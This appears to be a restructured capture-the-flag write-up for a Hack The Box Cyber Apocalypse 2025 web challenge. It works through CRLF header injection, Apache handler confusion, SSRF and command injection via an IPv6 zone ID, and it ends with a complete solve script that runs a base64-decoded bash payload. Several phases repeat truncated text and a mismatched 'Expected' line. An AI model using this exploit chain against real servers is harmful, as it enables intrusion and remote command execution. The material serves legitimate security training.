# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-01B8B4DB6AABE1CB`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: web/web_obsidian_enigma/readme.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_obsidian_enigma/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Cyber Attack 2nd February 2025 Prepared By: Souvlakia Challenge Author(s): Souvlakia Difficulty: Easy

## Concept

The cgi-bin files on error print the name of the user. This can lead to a CRLF injection. The application adds a Type for the .php files instead of securely setting the handler. This can lead to handler confusion as explained here. This vulnerability is now fixed for the most part in the latest versions of Apache. But we can see that the docker image is running an older version of Apache. This can lead to full GET SSRF attacks which gets us to the next step. The ip_address function is used to verify if the target is an IP address. As explained in this post, we can *bypass* this by giving an IPv6 adress with a % sign followed by our payload.

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic understanding of Apache's Architecture
- Basic understanding of CRLF Header Injection
- Basic Url Encoding knowledge

## Tools

python, file, docker

## Phases

### exploitation: Analyzing the source code

Opening the source code, we can see that the challenge is running an Apache server with an index.php file and a cgi-bin directory. The cgi files are written in Python and are used to interact with the server. Index page is a simple form that takes a Name and a Domain/IP address as input. Filling out the form we see that the Attack an IP button is disabled. As it says, it is only allowed for *trusted* users. Looking at the code of index.php: Buttons: Attack a domain: Visits the /cgi-bin/attack-do

```javascript
const isLocalIP = (ip) => {
    return ip === "127.0.0.1" || ip === "::1" || ip.startsWith("192.168.");
};

const userIP = "";
```

**Expected:** we see that the Attack an IP button is disabled.

### exploitation: Analyzing the source code (command 2)

Opening the source code, we can see that the challenge is running an Apache server with an index.php file and a cgi-bin directory. The cgi files are written in Python and are used to interact with the server. Index page is a simple form that takes a Name and a Domain/IP address as input. Filling out the form we see that the Attack an IP button is disabled. As it says, it is only allowed for *trusted* users. Looking at the code of index.php: Buttons: Attack a domain: Visits the /cgi-bin/attack-do

```python
#!/usr/bin/env python3

import cgi
import os
import re

def is_domain(target):
    return re.match(r'^(?!-)[a-zA-Z0-9-]{1,63}(?<!-)\.[a-zA-Z]{2,63}$', target)

form = cgi.FieldStorage()
name = form.getvalue('name')
target = form.getvalue('target')
if not name or not target:
    print('Location: ../?error=Hey, you need to provide a name and a target!')
    
elif is_domain(target):
    count = 1 # Increase this for an actual attack
    os.popen(f'ping -c {count} {target}') 
    print(f'Location: ../?result=Succesfully attacked {target}!')
else:
    print(f'Location: ../?error=Hey {name}, watch it!')
    
print('Content-Type: text/html')
print()
```

**Expected:** we see that the Attack an IP button is disabled.

### exploitation: Analyzing the source code (command 3)

Opening the source code, we can see that the challenge is running an Apache server with an index.php file and a cgi-bin directory. The cgi files are written in Python and are used to interact with the server. Index page is a simple form that takes a Name and a Domain/IP address as input. Filling out the form we see that the Attack an IP button is disabled. As it says, it is only allowed for *trusted* users. Looking at the code of index.php: Buttons: Attack a domain: Visits the /cgi-bin/attack-do

```python
...
try:
    count = 1 # Increase this for an actual attack
    os.popen(f'ping -c {count} {ip_address(target)}') 
    print(f'Location: ../?result=Succesfully attacked {target}!')
except:
    print(f'Location: ../?error=Hey {name}, watch it!')
...
```

**Expected:** we see that the Attack an IP button is disabled.

### analysis: Finding the vulnerability

The cgi-bin files on error print the name of the user. This can lead to a CRLF injection. The application adds a Type for the .php files instead of securely setting the handler. This can lead to handler confusion as explained here. This vulnerability is now fixed for the most part in the latest versions of Apache. But we can see that the docker image is running an older version of Apache. This can lead to full GET SSRF attacks which gets us to the next step. The ip_address function is used to ve

```python
print(f'Location: ../?error=Hey {name}, watch it!')
```

### exploitation: Exploitation

We begin with the handler confusion via CRLF injection. We can inject a new header to the response with the name parameter. Example: The response text is indeed the server status page. We can now perform a SSRF attack by setting the handler to proxy:http://127.0.0.1/cgi-bin/attack-ip. Some issues: The get parameters of the attack-ip page need to be url encoded. The zone_id of the IPv6 address needs to be url encoded as well, so we double encode it. We cant have / in the zone_id. The proxy seems

```python
handler = 'server-status'

r =  get(f'{url}/cgi-bin/attack-domain?target=test&name=asdfasfd%0d%0aLocation:/as%0d%0aContent-Type:{handler}%0d%0a%0d%0a')

print(r.text)
```

### flag_recovery: Getting the flag

The flag is located at /flag-.txt so we can use a command to get the flag and write it to a file in the webroot. Solve script:

```python
from requests import get
url = 'http://localhost:1337'

def quote(s):
    return ''.join([f'%{hex(ord(c))[2:]}' for c in s])
def dquote(s):
    return quote(quote(s))

from base64 import b64encode
payload = b64encode(b'cat /flag* > /var/www/html/flag.txt').decode()

handler = f'proxy:http://127.0.0.1/cgi-bin/attack-ip?name=asfs{quote('&')}target=::1{dquote(f"%; echo \"{payload}\" | base64 -d | bash")}{quote('&')}dummy='

get(f'{url}/cgi-bin/attack-domain?target=test&name=asdfasfd%0d%0aLocation:/as%0d%0aContent-Type:{handler}%0d%0a%0d%0a')

print(get(f'{url}/flag.txt').text)
```

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `web/web_obsidian_enigma/readme.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/web/web_obsidian_enigma/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
